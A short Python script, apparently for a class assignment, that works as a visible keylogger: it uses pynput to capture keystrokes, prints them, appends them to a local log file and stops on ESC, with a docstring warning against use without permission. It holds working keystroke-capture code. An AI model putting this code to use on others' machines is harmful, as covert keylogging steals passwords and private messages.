"""
EDUCATIONAL KEYLOGGER DEMO
------------------------------------
This program records keystrokes in a visible,
user-controlled environment ONLY.

The user must explicitly run this script.

Do NOT use on another person's computer without
permission. This is for assignment use only.
"""

from pynput import keyboard

log_file = "keylog.txt"

def on_press(key):
    try:
        key_text = str(key.char)
    except AttributeError:
        key_text = f"[{key}]"

    print("Key pressed:", key_text)

    with open(log_file, "a") as f:
        f.write(key_text)

def on_release(key):
    if key == keyboard.Key.esc:
        print("Exiting keylogger...")
        return False  # Stop the listener

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    print("Keylogger is running. Press ESC to stop.")
    listener.join()
